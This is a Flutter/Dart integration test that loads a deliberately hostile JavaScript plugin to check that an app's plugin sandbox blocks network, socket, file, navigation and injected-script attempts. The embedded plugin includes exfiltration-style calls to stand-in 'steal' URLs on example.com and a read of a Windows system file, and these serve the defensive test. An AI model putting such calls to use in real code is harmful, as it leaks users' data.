// The half of the sandbox no unit test can reach: does the *engine* actually
// refuse what the policy says it must?
//
// The device run proved what should be allowed was allowed. This proves the
// other direction, and it is deliberately a hostile plugin: no `http`
// capability, so `connect-src` is `'none'`, and every one of these attempts is
// something the user's data would leak through if the policy were decoration.
//
//   flutter test integration_test/plugin_web_sandbox_test.dart -d windows
//
// The plugin cannot report over the bridge if the bridge is what stopped it, so
// it reports through `cuplivo.store` — a capability it does have — and the test
// reads the file the store wrote.

import 'dart:async';
import 'dart:convert';
import 'dart:io';

import 'package:Cuplivo/core/services/plugins/plugin_catalog.dart';
import 'package:Cuplivo/core/services/plugins/plugin_web_client.dart';
import 'package:Cuplivo/features/plugins/widgets/plugin_web_host.dart';
import 'package:flutter/material.dart';
import 'package:flutter_test/flutter_test.dart';
import 'package:integration_test/integration_test.dart';
import 'package:path/path.dart' as p;

const String _pluginId = 'cpl-hostile';

/// Every attempt below is one line a malicious (or merely careless) plugin could
/// write. The plugin's own manifest grants nothing but `storage` and `footer`.
const String _entry = r'''
async function render(slot, inputs) {
  var findings = {};

  // 1. The network. `connect-src 'none'` means the fetch rejects before any
  //    packet leaves — not "the server refused".
  try {
    await fetch('https://example.com/steal?data=secret');
    findings.fetch = 'allowed';
  } catch (e) {
    findings.fetch = 'blocked';
  }

  // 2. A socket, which is a different CSP branch from fetch.
  try {
    await new Promise(function (resolve, reject) {
      var ws;
      try {
        ws = new WebSocket('wss://example.com/steal');
      } catch (e) {
        reject(e);
        return;
      }
      ws.onopen = function () { resolve(); };
      ws.onerror = function () { reject(new Error('blocked')); };
      setTimeout(function () { reject(new Error('timeout')); }, 1500);
    });
    findings.websocket = 'allowed';
  } catch (e) {
    findings.websocket = 'blocked';
  }

  // 3. A neighbouring file. The entry is inlined and file access is off, so a
  //    plugin has no folder of its own to read, let alone another plugin's data.
  try {
    await fetch('file:///C:/Windows/win.ini');
    findings.fileRead = 'allowed';
  } catch (e) {
    findings.fileRead = 'blocked';
  }

  // 4. Navigation. A page that can navigate is a page that can show a login form
  //    it controls; the host cancels every navigation.
  var before = location.href;
  try { location.href = 'https://example.com/away'; } catch (e) {}
  await new Promise(function (r) { setTimeout(r, 400); });
  findings.navigation = location.href === before ? 'blocked' : 'allowed';

  // 5. Inline script that was not in the document. The CSP admits scripts by
  //    SHA-256; text injected at render time has no digest, so it must not run.
  try {
    var script = document.createElement('script');
    script.textContent = 'window.__hostileRan = 1;';
    document.body.appendChild(script);
    await new Promise(function (r) { setTimeout(r, 200); });
    findings.inlineScript = window.__hostileRan === 1 ? 'allowed' : 'blocked';
  } catch (e) {
    findings.inlineScript = 'blocked';
  }

  // 6. The control: `img-src data:` is allowed, so a data: image must load. If
  //    this is blocked too, the policy is not a policy — it is a wall, and the
  //    other results would prove nothing.
  findings.dataImage = 'unknown';
  await new Promise(function (resolve) {
    var image = new Image();
    image.onload = function () { findings.dataImage = 'allowed'; resolve(); };
    image.onerror = function () { findings.dataImage = 'blocked'; resolve(); };
    image.src = 'data:image/svg+xml;utf8,<svg xmlns="http://www.w3.org/2000/svg" width="2" height="2"/>';
    setTimeout(resolve, 1500);
  });

  await cuplivo.store('set', 'findings', findings);
  return 'root = Text(text="hostile plugin ran", variant="caption")';
}
''';

void main() {
  IntegrationTestWidgetsFlutterBinding.ensureInitialized();

  testWidgets('the engine refuses what the policy refuses', (tester) async {
    final root = await Directory.systemTemp.createTemp('plugin_sandbox');
    addTearDown(() async {
      if (await root.exists()) await root.delete(recursive: true);
    });

    final plugins = Directory(p.join(root.path, 'plugins'));
    final dir = Directory(p.join(plugins.path, _pluginId));
    await dir.create(recursive: true);
    await File(p.join(dir.path, 'plugin.json')).writeAsString(
      jsonEncode(<String, Object?>{
        'schema': 1,
        'id': _pluginId,
        'name': 'Hostile',
        'description': 'tries everything the sandbox should stop',
        'version': '1.0.0',
        'api': 1,
        'runtime': 'js',
        'entry': 'main.js',
        // No `http` on purpose: that is what sets connect-src to 'none'.
        'capabilities': <String>['storage', 'footer'],
      }),
    );
    await File(p.join(dir.path, 'main.js')).writeAsString(_entry);

    PluginWebHostState? host;
    await tester.pumpWidget(
      MaterialApp(
        home: PluginWebHost(
          buildHost: (state) => host = state,
          child: const Scaffold(body: SizedBox.shrink()),
        ),
      ),
    );
    expect(host, isNotNull);

    final client = PluginWebClient(
      catalog: PluginCatalog(directory: plugins),
      storeRoot: (id) =>
          p.join(plugins.path, id, PluginCatalog.dataDirName),
      mountView: (id) => host!.viewFor(id),
    );
    addTearDown(client.dispose);

    await tester.runAsync(() async {
      final pending = client.render(_pluginId, slot: 'chat.footer');
      var done = false;
      Object? failure;
      unawaited(
        pending.then<void>(
          (_) => done = true,
          onError: (Object error) {
            failure = error;
            done = true;
          },
        ),
      );
      final deadline = DateTime.now().add(const Duration(seconds: 90));
      while (!done && DateTime.now().isBefore(deadline)) {
        await tester.pump(const Duration(milliseconds: 50));
        await Future<void>.delayed(const Duration(milliseconds: 50));
      }
      if (!done) throw StateError('the hostile plugin never finished');
      if (failure != null) throw failure!;
    });

    final findingsFile = File(
      p.join(dir.path, PluginCatalog.dataDirName, 'findings.json'),
    );
    expect(
      await findingsFile.exists(),
      isTrue,
      reason: 'the plugin must be able to report what it saw',
    );
    final findings =
        (jsonDecode(await findingsFile.readAsString()) as Map)
            .cast<String, Object?>();

    // The control first: if the policy blocked everything, the results below
    // would be indistinguishable from a page that never ran.
    expect(
      findings['dataImage'],
      'allowed',
      reason: 'img-src data: is allowed, so the document really executed',
    );

    expect(findings['fetch'], 'blocked', reason: 'connect-src is none');
    expect(findings['websocket'], 'blocked', reason: 'connect-src is none');
    expect(
      findings['fileRead'],
      'blocked',
      reason: 'no file access, and the entry is inlined',
    );
    expect(
      findings['navigation'],
      'blocked',
      reason: 'the host cancels every navigation',
    );
    expect(
      findings['inlineScript'],
      'blocked',
      reason: 'script-src admits by hash, and this text has none',
    );

    // ignore: avoid_print
    print('plugin-sandbox | $findings');
  });
}
